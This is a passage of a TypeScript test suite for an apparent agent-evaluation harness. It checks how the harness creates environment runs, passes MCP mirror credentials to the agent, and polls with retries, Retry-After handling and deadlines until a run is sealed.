              environmentVersionId: versionId,
              createdAt: new Date().toISOString(),
            } as never,
            executionId,
            span,
            files: [],
            outputDirectory: "/nonexistent/hue-case",
          },
          target: async (_inputs, context) => {
            seen = context;
            return { done: true };
          },
        }),
      );
      return { output, seen: seen!, warnings, returnedAt: Date.now() };
    } finally {
      process.emitWarning = original;
      await hue.shutdown();
    }
  }
  const statusReads = (api: ReturnType<typeof worldApi>) =>
    api.requests.filter(
      (request) => request.method === "GET" && request.path === `/environment-runs/${runId}`,
    ).length;

  test("creates the world with the case context, hands the agent the mirrors and returns only once the world is sealed", async () => {
    const api = worldApi({ graceMs: 300 });
    const { output, seen, warnings, returnedAt } = await runCase(api);
    expect(output).toEqual({ done: true });
    const create = api.requests.find((request) => request.path === "/environment-runs")!;
    expect(create.body).toMatchObject({
      idempotencyKey: `execution:${executionId}`,
      executionId,
      ttlSeconds: 600,
      agentRevision: "tester@abc123",
    });
    expect(create.body!.traceparent).toMatch(/^00-[0-9a-f]{32}-[0-9a-f]{16}-01$/);
    // The agent got the world and its first MCP mirror as `mcp`; no legacy capability was minted
    // and no Hue-native tools were bound for a gateway world.
    expect(seen.world).toMatchObject({ id: runId, token });
    expect(seen.mcp).toEqual({
      url: servedFrom(api.baseUrl, mirror),
      token,
      expiresAt: seen.world!.expiresAt,
    });
    expect(seen.tools).toEqual({});
    expect(api.requests.some((request) => request.path.endsWith("/mcp-capability"))).toBe(false);
    expect(warnings).toEqual([]);
    const paths = api.requests.map((request) => request.path);
    const finish = paths.indexOf(`/environment-runs/${runId}/finish`);
    expect(finish).toBeGreaterThan(paths.indexOf("/environment-runs"));
    expect(api.requests[finish]!.body).toEqual({
      idempotencyKey: `execution:${executionId}:completed`,
      status: "completed",
    });
    // Completion refuses an open world, so the target waits out the grace and reads the seal.
    expect(paths.lastIndexOf(`/environment-runs/${runId}`)).toBeGreaterThan(finish);
    expect(statusReads(api)).toBe(1);
    const read = api.requests.at(-1)!;
    expect(read.at - api.requests[finish]!.at).toBeGreaterThanOrEqual(300);
    expect(returnedAt).toBeGreaterThanOrEqual(read.at);
  });

  test("keeps reading the status while the world is still completing after its grace", async () => {
    const api = worldApi({ graceMs: 50, lagReads: 2 });
    const { output } = await runCase(api);
    expect(output).toEqual({ done: true });
    expect(statusReads(api)).toBe(3);
  });

  test("status reads that stay unavailable past the client's retries are polled until the seal", async () => {
    // Four failures exhaust one getRun's attempts; the wait asks again and the fifth read fails
    // once more before the sixth finds the seal.
    const api = worldApi({ graceMs: 50, failedReads: { count: 5, status: 503 } });
    const { output } = await runCase(api);
    expect(output).toEqual({ done: true });
    expect(statusReads(api)).toBe(6);
  });

  test("a 429 that outlasts the client's retries waits its Retry-After, not the poll interval", async () => {
    const api = worldApi({
      graceMs: 50,
      failedReads: { count: 1, status: 429, retryAfter: "1" },
    });
    const { output } = await runCase(api, { maxAttempts: 1, sealTiming: { pollMs: 20 } });
    expect(output).toEqual({ done: true });
    const [refused, sealed] = api.requests.filter(
      (request) => request.method === "GET" && request.path === `/environment-runs/${runId}`,
    );
    expect(sealed!.at - refused!.at).toBeGreaterThanOrEqual(950);
  });

  test("a Retry-After longer than the time left waits only until the deadline", async () => {
    const api = worldApi({
      graceMs: 50,
      failedReads: { count: 100, status: 503, retryAfter: "5" },
    });
    const started = performance.now();
    const failure = await runCase(api, {
      maxAttempts: 1,
      sealTiming: { pollMs: 20, waitMs: 300 },
    }).catch((error: unknown) => error);
    expect(failure).toBeInstanceOf(TargetOutcomeUncertainError);
    expect(performance.now() - started).toBeLessThan(2_000);
    // A timer that fires a moment early may let one more read start before the deadline.
    expect(statusReads(api)).toBeLessThanOrEqual(2);
  });

  test("a world that never seals ends the wait at its deadline as an uncertain outcome", async () => {
    const api = worldApi({ graceMs: 50, lagReads: Number.POSITIVE_INFINITY });
    const started = performance.now();
    const failure = await runCase(api, { sealTiming: { pollMs: 20, waitMs: 300 } }).catch(
      (error: unknown) => error,
    );
    expect(failure).toBeInstanceOf(TargetOutcomeUncertainError);
    expect(((failure as Error).cause as Error).message).toBe(
      `World ${runId} was not sealed after its completion grace`,
    );
    const elapsed = performance.now() - started;
    expect(elapsed).toBeGreaterThanOrEqual(300);
    expect(elapsed).toBeLessThan(2_000);
    // It kept polling until the deadline rather than giving up after one read.
    expect(statusReads(api)).toBeGreaterThan(3);
  });

  test("a status read that never answers is cut off at the deadline", async () => {
    const api = worldApi({ graceMs: 50, hangReads: true });
    const started = performance.now();
    const failure = await runCase(api, { sealTiming: { waitMs: 300 } }).catch(
      (error: unknown) => error,
    );
    expect(failure).toBeInstanceOf(TargetOutcomeUncertainError);
    expect(((failure as Error).cause as Error).message).toBe(
      `World ${runId} was not sealed after its completion grace`,
    );
    // Without the deadline the read would hold for the client's 10 s request timeout, four times.
    expect(performance.now() - started).toBeLessThan(2_000);
    expect(statusReads(api)).toBeLessThanOrEqual(2);
  });

  test("a status read the server refuses outright ends the wait as an uncertain outcome", async () => {
    const api = worldApi({ graceMs: 50, failedReads: { count: 1, status: 404 } });
    await expect(runCase(api)).rejects.toBeInstanceOf(TargetOutcomeUncertainError);
    expect(statusReads(api)).toBe(1);
  });

  test("a finish refused while the world is completing still waits for the seal", async () => {
    const api = worldApi({ graceMs: 100, finishConflict: true });
    const { output } = await runCase(api);
    expect(output).toEqual({ done: true });
    // One read recovers the refused finish; the next, after the grace, finds the seal.
    expect(statusReads(api)).toBe(2);
  });
});
